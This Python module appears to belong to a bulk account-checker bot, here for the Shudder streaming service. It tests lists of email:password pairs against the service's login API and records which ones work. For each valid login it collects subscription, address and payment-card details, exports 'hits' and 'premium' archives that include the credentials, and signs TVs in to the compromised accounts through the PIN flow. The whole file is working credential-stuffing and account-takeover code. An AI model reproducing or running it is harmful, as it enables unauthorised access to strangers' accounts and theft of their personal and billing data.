"""Shudder checker + TV activation (requests-only, no browser).

AMC Networks / Dice (Vesper) platform, from the public web
bundle at watch.shudder.com + dummy/live probes 2026-12-15:
  - API base https://web.api.onvesper.com, realm dce.shudder,
    public web x-api-key from the bundle (not a user secret).
  - Login: POST /api/v2/login {id: email, secret: password}
    -> 201 {authorisationToken, refreshToken,
    missingInformationStatus}; dummy -> 404 NOT_FOUND
    failedAuthentication (real wrong-password verdict, no
    captcha demanded). 424 = challenge (captcha/email PIN).
  - Capture (Bearer authorisationToken):
      GET /api/v2/user/profile
      GET /api/v2/licence-family?includeEntitlements=ALL_LICENCES
        (plan/family/price/period/expiry/auto-renew/trial/
         purchase + renewal price/max concurrency/downloads)
      GET /api/v2/customer/cards
        (card brand/last4/expiry, licence status per card)
      GET /api/v2/user/preferences, /api/v2/user/address
    JWT claims add role/entitlement licence ids/profile id.
    Premium = an ACTIVE licence in licence-family (or card
    licence ACTIVE); absent stays —, never invented.
  - TV activation (watch.shudder.com/tv-login, 6-digit PIN):
      POST /api/v3/token/alt/pin/{pin}/session {}
        -> pin session (dummy pin -> 404 "Unable to fetch
           PIN meta session", shape proven)
      POST /api/v3/token/alt/pin/session/{pinSession}
        {refreshToken, journey: "SIGN_IN"}
    Success claimed only on explicit 2xx from the confirm.
Credentials never via the free-proxy pool — direct egress
or CHECKER_PROXY. Passwords/tokens never printed or written
to results; mail:pass only in hit blocks of results/ZIP.
"""
from __future__ import annotations

import base64
import json
import re

import streamcheck as sc

SERVICE = "Shudder"
EMOJI = "🎃"
CMD = "shudder"
TV_CMD = "shuddertv"
BULK_CAP = sc.BULK_CAP
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://watch.shudder.com"
API = "https://web.api.onvesper.com"
REALM = "dce.shudder"
# Public web client key shipped in the watch.shudder.com bundle.
_API_KEY = "857a1e5d-e35e-4fdf-805b-a87b6f8364bf"
LOGIN_URL = API + "/api/v2/login"
CAPTURE_PATHS = (
    "/api/v2/user/profile",
    "/api/v2/licence-family?includeEntitlements=ALL_LICENCES",
    "/api/v2/customer/cards",
    "/api/v2/user/preferences",
    "/api/v2/user/address",
)
SESSION_COOKIE_NAMES = ("dice:authToken", "dice:refreshToken")

parse_shudder_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_shudder_cookies(data, filename=""):
    # Shudder web keeps tokens in localStorage, not cookies;
    # accept a token file only if it carries both tokens.
    sessions = sc.parse_cookies(data, filename,
                                SESSION_COOKIE_NAMES)
    return [s for s in sessions
            if s.get("cookies", {}).get("dice:authToken")]


def extract_shudder_code(text):
    """TV PIN (6 digits) or tv-login link with ?pin=."""
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"[?&]pin=(\d{4,8})", s)
    if m:
        return m.group(1)
    if "shudder.com" in s.lower():
        return None
    compact = re.sub(r"[\s\-]+", "", s)
    if compact.isdigit() and 4 <= len(compact) <= 8:
        return compact
    return None


def _headers(token=None):
    h = {"x-api-key": _API_KEY, "Realm": REALM,
         "Content-Type": "application/json",
         "Accept": "application/json"}
    if token:
        h["Authorization"] = "Bearer %s" % token
    return h


def _session():
    return sc.make_session(BASE, BASE + "/login")


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


def _jwt_claims(token):
    try:
        payload = str(token).split(".")[1]
        payload += "=" * (-len(payload) % 4)
        return json.loads(base64.urlsafe_b64decode(payload))
    except Exception:
        return {}


def _money(obj):
    if not isinstance(obj, dict):
        return None, None
    total = obj.get("total", obj.get("amount"))
    scale = obj.get("scale", 2)
    currency = obj.get("currency")
    if total is None:
        return None, currency
    try:
        value = float(total) / (10 ** int(scale))
        return ("%.2f" % value).rstrip("0").rstrip("."), currency
    except Exception:
        return str(total), currency


def _is_guest_licence(entry):
    """Dice gives every account an ACTIVE 'Guest' licence
    (type FREE, rank 0, purchaseStrategy NONE) -- that is the
    free tier, NOT premium (2026-12-16: 12 AMC+ Guest accounts
    stocked as Premium). Only explicit FREE/Guest is excluded;
    complimentary paid licences stay premium."""
    if not isinstance(entry, dict):
        return False
    licence = entry.get("licence") or {}
    ltype = str(licence.get("type") or entry.get("type")
                or "").upper()
    name = str(licence.get("name") or entry.get("name")
               or "").strip().lower()
    return ltype == "FREE" or name in ("guest", "free",
                                       "guest license",
                                       "guest licence")

def _active_licence(family_body):
    """Best licence entry: ACTIVE first, then any with status."""
    entries = []
    if isinstance(family_body, dict):
        for fam in family_body.get("licenceFamilies") or []:
            if not isinstance(fam, dict):
                continue
            for entry in fam.get("licences") or []:
                if isinstance(entry, dict):
                    entries.append((fam, entry))
        for entry in family_body.get("nonFamilyBasedLicences") \
                or []:
            if isinstance(entry, dict):
                entries.append(({}, entry))
    def _status(entry):
        return str(entry.get("status") or
                   (entry.get("licenceStatus") or {})
                   .get("status") or "").upper()
    for fam, entry in entries:
        if _status(entry) == "ACTIVE" and \
                not _is_guest_licence(entry):
            return fam, entry
    # Former paid licence (has expiry/payment) beats Guest;
    # INACTIVE catalogue entries with neither are not owned.
    for fam, entry in entries:
        if _is_guest_licence(entry):
            continue
        ls = entry.get("licenceStatus") or {}
        pay = ls.get("licencePayment") or {}
        if ls.get("expiryTimestamp") or pay.get("expiryTimestamp") \
                or pay.get("purchaseTimestamp"):
            return fam, entry
    for fam, entry in entries:
        if _is_guest_licence(entry):
            return fam, entry
    return entries[0] if entries else ({}, {})


def build_capture(email, profile, family_body, cards_body,
                  prefs, address, claims, live_check=""):
    profile = profile if isinstance(profile, dict) else {}
    cards_body = cards_body if isinstance(cards_body, dict) else {}
    prefs = prefs if isinstance(prefs, dict) else {}
    address = address if isinstance(address, dict) else {}
    claims = claims or {}
    fam, entry = _active_licence(family_body)
    licence = entry.get("licence") or {}
    lstatus = entry.get("licenceStatus") or {}
    payment = lstatus.get("licencePayment") or {}
    status = sc.scalar(entry.get("status") or
                       lstatus.get("status"))
    premium = bool(status and str(status).upper() == "ACTIVE"
                   and not _is_guest_licence(entry))
    expiry = sc.fmt_date(lstatus.get("expiryTimestamp") or
                         payment.get("expiryTimestamp"))
    price, currency = _money(payment.get("transaction"))
    renewal_price, renewal_currency = _money(
        payment.get("upcomingRenewalPrice"))
    if price is None:
        amounts = licence.get("amounts") or []
        if amounts and isinstance(amounts[0], dict):
            price, currency = _money(amounts[0])
    strategy = licence.get("purchaseStrategy") or {}
    trial_details = licence.get("trialDetails") or {}
    trial_eligibility = None
    if isinstance(family_body, dict):
        trial_eligibility = ((family_body.get(
            "customerSpecificData") or {}).get(
            "freeTrialRelated") or {}).get(
            "triagedEligibilityStatus")
    cards = [c for c in (cards_body.get("cards") or [])
             if isinstance(c, dict)]
    card = cards[0] if cards else {}
    if not premium:
        for c in cards:
            for lic in c.get("licences") or []:
                if str(lic.get("status", "")).upper() == "ACTIVE" \
                        and not _is_guest_licence(lic):
                    premium = True
                    status = status or "ACTIVE"
                    card = c
    auto_renew = sc.scalar(lstatus.get("autoRenewingStatus"))
    if auto_renew is None and card.get("licences"):
        auto_renew = sc.scalar(
            card["licences"][0].get("licenceAutoRenewingStatus"))
    provider = (entry.get("paymentProviderInfo") or
                payment.get("paymentProviderInfo") or {})
    download = licence.get("contentDownload") or {}
    ent = claims.get("ent") or {}
    plan = sc.scalar(licence.get("name"))
    if premium and plan:
        plan_label = "Shudder %s" % plan
    elif premium:
        plan_label = "Shudder (active licence)"
    elif profile:
        plan_label = ("Free (Guest)"
                      if _is_guest_licence(entry)
                      else "Free / no subscription")
    else:
        plan_label = None
    cap = {
        "membership": ("Premium" if premium else
                       "Free" if profile else None),
        "plan": plan_label,
        "plan_name": plan,
        "plan_family": sc.scalar(fam.get("familyName")),
        "licence_id": sc.scalar(licence.get("id")),
        "licence_type": sc.scalar(licence.get("type")),
        "subscription_status": status or
            ("No subscription" if profile else None),
        "is_premium": premium if profile else None,
        "plan_active": bool(premium) if profile else None,
        "period": sc.scalar(strategy.get("subscriptionPeriod")),
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": sc.days_left(expiry),
        "auto_renew": auto_renew,
        "purchase_date": sc.fmt_date(
            payment.get("purchaseTimestamp")),
        "payment_event": sc.scalar(
            payment.get("paymentEventType")),
        "trial": sc.scalar(trial_details.get("type") or
                           trial_details.get("duration")),
        "trial_eligibility": sc.scalar(trial_eligibility),
        "price": price,
        "currency": currency or renewal_currency,
        "renewal_price": renewal_price,
        "max_concurrency": sc.scalar(
            licence.get("maxConcurrency")),
        "downloads": sc.scalar(download.get("permission")),
        "discount_status": sc.scalar(
            entry.get("appliedDiscountStatus")),
        "payment_method": sc.scalar(
            card.get("paymentMethodType") or provider.get("type")),
        "payment_brand": sc.scalar(card.get("cardType")),
        "payment_last4": sc.scalar(card.get("last4Digits")),
        "card_expiry": (
            "%02d/%s" % (card["expiryMonth"], card["expiryYear"])
            if card.get("expiryMonth") and
            card.get("expiryYear") else None),
        "cards_count": len(cards) if cards_body else None,
        "billed_via": sc.scalar(provider.get("type")),
        "email_masked": sc.mask_email(
            profile.get("contactEmail") or profile.get("id")
            or email),
        "email_update_status": sc.scalar(
            profile.get("emailUpdateStatus")),
        "password_status": sc.scalar(
            profile.get("passwordStatus")),
        "country": sc.scalar(
            address.get("countryCode") or address.get("country")
            or claims.get("loc")),
        "language": sc.scalar(profile.get("preferredLocale") or
                              prefs.get("subTitleLanguage")),
        "member_since": sc.fmt_date(profile.get("createdDate")),
        "role": sc.scalar(claims.get("rol")),
        "entitlement_ids": (", ".join(
            str(x) for x in ent.get("gei") or [])
            if isinstance(ent, dict) and ent.get("gei")
            else None),
        "profile_id": sc.scalar(
            (claims.get("pro") or {}).get("id")
            if isinstance(claims.get("pro"), dict) else None),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    if cap["payment_last4"]:
        digits = re.sub(r"\D", "", str(cap["payment_last4"]))
        cap["payment_last4"] = digits[-4:] if digits else None
    return cap


def _fetch_capture(s, token):
    bodies, notes = {}, []
    for path in CAPTURE_PATHS:
        try:
            resp = sc.request(s, "get", API + path,
                              headers=_headers(token))
        except Exception as exc:
            notes.append("%s %s" % (path.split("?")[0],
                                    type(exc).__name__))
            continue
        notes.append("%s HTTP %s" % (path.split("?")[0],
                                     resp.status_code))
        bodies[path] = sc.resp_json(resp)
    return bodies, "; ".join(notes)


def _capture_from_bodies(email, bodies, claims, live_check):
    def pick(fragment):
        for path, body in bodies.items():
            if fragment in path:
                return body
        return {}
    return build_capture(
        email, pick("/user/profile"), pick("/licence-family"),
        pick("/customer/cards"), pick("/user/preferences"),
        pick("/user/address"), claims, live_check=live_check)


def check_shudder_account(email, password, session=None):
    s = session or _session()
    try:
        resp = sc.request(s, "post", LOGIN_URL,
                          headers=_headers(),
                          json={"id": email, "secret": password})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Shudder login %s — password NOT tested."
                     % type(exc).__name__, email)
    body = sc.resp_json(resp)
    text = resp.text or ""
    if resp.status_code in (200, 201) and \
            body.get("authorisationToken"):
        token = body["authorisationToken"]
        bodies, notes = _fetch_capture(s, token)
        cap = _capture_from_bodies(
            email, bodies, _jwt_claims(token),
            "login ok; capture: %s" % notes)
        cap["login_route"] = "Dice API mail:pass"
        return {"alive": True, "verdict": "alive",
                "detail": "Shudder login ok.",
                "email": email, "capture": cap,
                "token": {"authorisationToken": token,
                          "refreshToken":
                              body.get("refreshToken")}}
    classified = sc.classify_error(SERVICE, resp.status_code, text)
    if classified:
        return _fail(classified[0], classified[1], email)
    code = str(body.get("code") or "")
    messages = " ".join(str(m) for m in body.get("messages") or [])
    if resp.status_code == 424 or "challenge" in text.lower():
        return _fail("captcha",
                     "Shudder asked for a challenge (HTTP %s) "
                     "— password NOT proven wrong."
                     % resp.status_code, email)
    if "failedAuthentication" in messages or \
            (resp.status_code == 404 and code == "NOT_FOUND"):
        return _fail("wrong_password",
                     "Shudder failedAuthentication — "
                     "email/password rejected.", email)
    return _fail("login_rejected",
                 "Shudder login HTTP %s %s — not proven wrong "
                 "password." % (resp.status_code, code), email)


def check_shudder_cookies(cookies, source_name=""):
    token = (cookies or {}).get("dice:authToken")
    if not token:
        return _fail("session_expired",
                     "Shudder token file has no auth token.")
    s = _session()
    bodies, notes = _fetch_capture(s, token)
    profile = {}
    for path, body in bodies.items():
        if "/user/profile" in path:
            profile = body
    if not profile:
        return _fail("session_expired",
                     "Shudder token session not recognised "
                     "(%s)." % notes)
    cap = _capture_from_bodies(
        profile.get("contactEmail"), bodies, _jwt_claims(token),
        "token session; %s" % notes)
    cap["login_route"] = "token file"
    return {"alive": True, "verdict": "alive",
            "detail": "Shudder token session alive.",
            "email": profile.get("contactEmail"),
            "capture": cap,
            "token": {"authorisationToken": token,
                      "refreshToken":
                          (cookies or {}).get("dice:refreshToken")}}


def try_shudder_tv_login(code, accounts, session_factory=None):
    """Approve TV PIN; success only on explicit confirm 2xx."""
    code = extract_shudder_code(code) or re.sub(
        r"[\s\-]+", "", str(code or ""))
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "detail": "0 checked accounts loaded.",
                "tried": 0, "account": None}
    ordered = sorted(accounts, key=sc.account_strength,
                     reverse=True)[:MAX_ACCOUNTS_PER_CODE]
    shapes = []
    for acc in ordered:
        token = (acc or {}).get("token") or {}
        refresh = token.get("refreshToken")
        if not refresh:
            shapes.append("no refresh token")
            continue
        s = session_factory() if session_factory else _session()
        try:
            resp = sc.request(
                s, "post",
                API + "/api/v3/token/alt/pin/%s/session" % code,
                headers=_headers(token.get("authorisationToken")),
                json={})
        except Exception as exc:
            shapes.append("pin session %s" % type(exc).__name__)
            continue
        body = sc.resp_json(resp)
        shapes.append("pin session HTTP %s" % resp.status_code)
        if resp.status_code == 404:
            return {"ok": False, "verdict": "tv_code_invalid",
                    "detail": "Shudder rejected the TV PIN "
                              "(404) — get a fresh code from "
                              "the TV and retry.",
                    "tried": len(ordered), "account": acc}
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified and classified[0] in STOP_VERDICTS:
            return {"ok": False, "verdict": classified[0],
                    "detail": classified[1],
                    "tried": len(ordered), "account": acc}
        pin_session = (body.get("pinSession") or body.get("id")
                       or body.get("sessionId") or
                       body.get("token"))
        if resp.status_code not in (200, 201) or not pin_session:
            continue
        try:
            resp2 = sc.request(
                s, "post",
                API + "/api/v3/token/alt/pin/session/%s"
                % pin_session,
                headers=_headers(token.get("authorisationToken")),
                json={"refreshToken": refresh,
                      "journey": "SIGN_IN"})
        except Exception as exc:
            shapes.append("confirm %s" % type(exc).__name__)
            continue
        shapes.append("confirm HTTP %s" % resp2.status_code)
        if resp2.status_code in (200, 201, 204):
            return {"ok": True, "verdict": "activated",
                    "detail": "Shudder explicitly approved "
                              "the TV PIN.",
                    "tried": len(ordered), "account": acc}
        classified = sc.classify_error(
            SERVICE, resp2.status_code, resp2.text or "")
        if classified and classified[0] in STOP_VERDICTS:
            return {"ok": False, "verdict": classified[0],
                    "detail": classified[1],
                    "tried": len(ordered), "account": acc}
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": ("TV PIN not approved (%s). Finish on "
                       "your phone: watch.shudder.com/tv-login "
                       "signed in to the checked account, "
                       "enter the TV PIN."
                       % "; ".join(shapes[:4])),
            "tried": len(ordered), "account": ordered[0]}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan name", "plan_name"), ("Plan family", "plan_family"),
    ("Licence ID", "licence_id"),
    ("Licence type", "licence_type"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Period", "period"), ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"),
    ("Purchase date", "purchase_date"),
    ("Payment event", "payment_event"), ("Trial", "trial"),
    ("Trial eligibility", "trial_eligibility"),
    ("Price", "price"), ("Currency", "currency"),
    ("Renewal price", "renewal_price"),
    ("Max concurrency", "max_concurrency"),
    ("Downloads", "downloads"),
    ("Discount status", "discount_status"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Card expiry", "card_expiry"),
    ("Cards", "cards_count"), ("Billed via", "billed_via"),
    ("Email", "email_masked"),
    ("Email update status", "email_update_status"),
    ("Password status", "password_status"),
    ("Country", "country"), ("Language", "language"),
    ("Member since", "member_since"), ("Role", "role"),
    ("Entitlement IDs", "entitlement_ids"),
    ("Profile ID", "profile_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"plan_name", "plan_family", "licence_id",
            "licence_type", "period", "expiry",
            "next_payment_date", "days_left", "auto_renew", "on_hold",
            "purchase_date", "payment_event", "price",
            "currency", "renewal_price", "max_concurrency",
            "downloads", "discount_status", "payment_method",
            "payment_brand", "payment_last4", "card_expiry",
            "billed_via"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_name", "plan_family",
      "licence_id", "licence_type", "subscription_status",
      "is_premium", "plan_active", "period", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "purchase_date", "payment_event", "trial",
      "trial_eligibility", "price", "currency",
      "renewal_price", "max_concurrency", "downloads",
      "discount_status")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_brand", "payment_last4",
      "card_expiry", "cards_count", "billed_via")),
    ("Account", "user", "👤",
     ("email_masked", "email_update_status",
      "password_status", "country", "language",
      "member_since", "role", "entitlement_ids",
      "profile_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_shudder_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_shudder_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_shudder_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                                  on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_shudder_summary(results, total, meta=None,
                           stopped=None):
    return sc.format_summary(SERVICE, EMOJI, TV_CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
